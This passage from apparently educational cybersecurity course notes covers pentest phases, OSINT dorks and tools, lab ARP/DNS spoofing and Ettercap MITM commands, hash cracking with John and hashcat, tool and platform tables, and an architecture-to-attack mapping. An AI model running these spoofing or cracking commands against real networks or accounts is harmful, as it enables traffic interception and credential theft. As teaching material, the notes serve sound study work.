   ├── Port scanning
   ├── Service version detection
   ├── OS fingerprinting
   └── Vulnerability scanning (OpenVAS, Nessus)

3. EXPLOITATION
   ├── Metasploit modules
   ├── Manual exploitation
   └── Custom exploits

4. POST EXPLOITATION
   ├── Privilege escalation
   ├── Lateral movement
   ├── Data exfiltration (simulated)
   └── Persistence mechanisms

5. REPORTING
   ├── Document all findings
   ├── Risk ratings (CVSS scores)
   └── Remediation recommendations
```

### OSINT Techniques

```bash
# Google Dorks (passive reconnaissance)
site:yourdomain.com filetype:pdf
site:yourdomain.com inurl:admin
site:yourdomain.com ext:sql
"@yourdomain.com" -site:yourdomain.com  # email leaks

# Shodan (search internet-exposed devices)
# shodan.io → search your IP or domain

# theHarvester (email/subdomain harvest)
theHarvester -d yourdomain.com -b google,linkedin,bing

# Sublist3r (subdomain enumeration)
sublist3r -d yourdomain.com

# WHOIS information
whois yourdomain.com
```

### Network Attacks

```bash
# ARP Spoofing (MITM on local network — your lab only!)
sudo arpspoof -i eth0 -t 192.168.56.101 192.168.56.1

# Combined with Wireshark to capture traffic:
sudo wireshark &

# DNS Spoofing (with dnsspoof)
sudo dnsspoof -i eth0 -f hosts.txt

# Man-in-the-Middle with Ettercap (your lab):
sudo ettercap -T -q -M arp:remote /192.168.56.101// /192.168.56.1//
```

### Password Attacks

```bash
# Hash cracking (if you dump hashes from Metasploitable)
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# Hashcat (GPU accelerated)
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt  # MD5
hashcat -m 1800 -a 0 hashes.txt wordlist.txt  # SHA-512

# Online rainbow tables (for educational lookup only):
# crackstation.net (don't submit real production hashes)
```

---

## 12. Tools Reference

### Essential Cybersecurity Tools

| Category         | Tool             | Purpose                      |
| ---------------- | ---------------- | ---------------------------- |
| **Scanning**     | nmap             | Port and service scanning    |
| **Web**          | Burp Suite       | Web proxy, scanner, intruder |
| **Web**          | OWASP ZAP        | Open-source web scanner      |
| **Web**          | sqlmap           | Automated SQL injection      |
| **Exploitation** | Metasploit       | Exploit framework            |
| **Password**     | John the Ripper  | Hash cracking                |
| **Password**     | hashcat          | GPU hash cracking            |
| **Password**     | Hydra            | Online brute force           |
| **Recon**        | theHarvester     | OSINT email/subdomain        |
| **Recon**        | sublist3r        | Subdomain enumeration        |
| **Network**      | Wireshark        | Packet capture/analysis      |
| **Network**      | tcpdump          | CLI packet capture           |
| **Network**      | Ettercap         | MITM attacks                 |
| **Binary**       | GDB + PEDA       | Debugger for exploitation    |
| **Binary**       | pwntools         | Python exploit framework     |
| **Binary**       | ROPgadget        | Find ROP gadgets             |
| **Binary**       | radare2          | Reverse engineering          |
| **Fuzzing**      | AFL              | Coverage-based fuzzer        |
| **Vuln Scan**    | OpenVAS / Nessus | Vulnerability scanner        |

### Learning Platforms (Hands-On)

| Platform                | URL                          | Focus                        |
| ----------------------- | ---------------------------- | ---------------------------- |
| TryHackMe               | tryhackme.com                | Beginner-friendly, guided    |
| HackTheBox              | hackthebox.com               | Intermediate machines        |
| PortSwigger Web Academy | portswigger.net/web-security | Web vulnerabilities (free!)  |
| PicoCTF                 | picoctf.org                  | CTF challenges               |
| VulnHub                 | vulnhub.com                  | Downloadable VMs             |
| OWASP WebGoat           | Local install                | Intentionally vulnerable app |

### CTF (Capture The Flag) Resources

CTFs are competitions where you exploit intentionally vulnerable systems to find "flags" — excellent for applying architecture knowledge:

```bash
# Install CTF tools
sudo apt install binwalk foremost steghide exiftool
pip install pwntools

# Common CTF categories:
# - pwn (binary exploitation — directly uses register/memory knowledge)
# - web (web vulnerabilities)
# - forensics (memory dumps, file analysis)
# - crypto (cryptographic attacks)
# - reversing (reverse engineering binaries)
```

---

## Summary: Architecture → Security Mapping

| Architecture Component        | Security Concept    | Attack                    | Defense              |
| ----------------------------- | ------------------- | ------------------------- | -------------------- |
| **Memory (shared data+code)** | Von Neumann flaw    | Code injection, shellcode | NX bit, W^X          |
| **Stack (return address)**    | Control flow        | Buffer overflow           | Stack canaries, ASLR |
| **Heap**                      | Dynamic memory      | Heap overflow, UAF        | Safe allocators      |
| **Program Counter**           | Instruction pointer | ROP, ret2libc             | CFI, shadow stack    |
| **Registers (general)**       | Temporary data      | Side channels, cold boot  | Constant-time code   |
| **ALU**                       | Arithmetic          | Integer overflow          | Bounds checking      |
| **Control Unit**              | Speculative exec    | Spectre, Meltdown         | Microcode patches    |
| **Input Register**            | User input          | SQLi, XSS, CMDi           | Input validation     |
| **Output Register**           | Data display        | Data exfiltration         | Output encoding      |
| **Bus**                       | Data in transit     | Bus snooping, DMA         | Encryption, IOMMU    |
| **Multiplexer/Decoder**       | Address resolution  | Memory disclosure         | KASLR, SMEP          |

---

_Notes compiled from Gate Smashers Computer Architecture lecture — enhanced with cybersecurity context for university cybersecurity students._

_All practical labs are intended for use on your own systems, Metasploitable2, and other intentionally vulnerable environments only. Always obtain explicit written permission before testing any system you do not own._
